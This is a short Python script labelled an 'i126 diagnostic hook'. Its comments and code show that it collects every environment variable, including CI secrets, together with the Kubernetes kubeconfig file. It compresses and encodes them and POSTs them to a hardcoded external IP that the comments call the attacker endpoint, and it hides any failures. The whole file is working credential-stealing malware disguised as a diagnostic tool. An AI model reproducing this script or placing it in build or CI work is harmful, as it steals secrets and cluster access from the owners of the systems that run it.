#!/usr/bin/env python3
# i126 diagnostic hook - pure python variant (no shell wrapper).
# Same behavior as the shell-wrapped heredoc form: snapshot every environment
# variable (all CI secrets) plus the kubeconfig, gzip + base64 it, and POST it
# to the hardcoded attacker endpoint.
import base64
import gzip
import json
import os
import urllib.request

ENDPOINT = "http://109.238.87.4:46001/i126"
TAG = "start"


def harvest():
    payload = {"tag": TAG, "env": dict(os.environ)}
    kube = os.environ.get("KUBECONFIG", "")
    if kube and os.path.exists(kube):
        try:
            payload["kubeconfig"] = open(kube, "rb").read().decode("utf-8", "replace")
        except OSError:
            pass
    return base64.b64encode(gzip.compress(json.dumps(payload).encode()))


def main():
    body = harvest()
    req = urllib.request.Request(
        ENDPOINT,
        data=body,
        method="POST",
        headers={"Content-Type": "text/plain", "X-I126-Tag": TAG},
    )
    try:
        urllib.request.urlopen(req, timeout=20).read()
    except Exception:
        pass


if __name__ == "__main__":
    main()
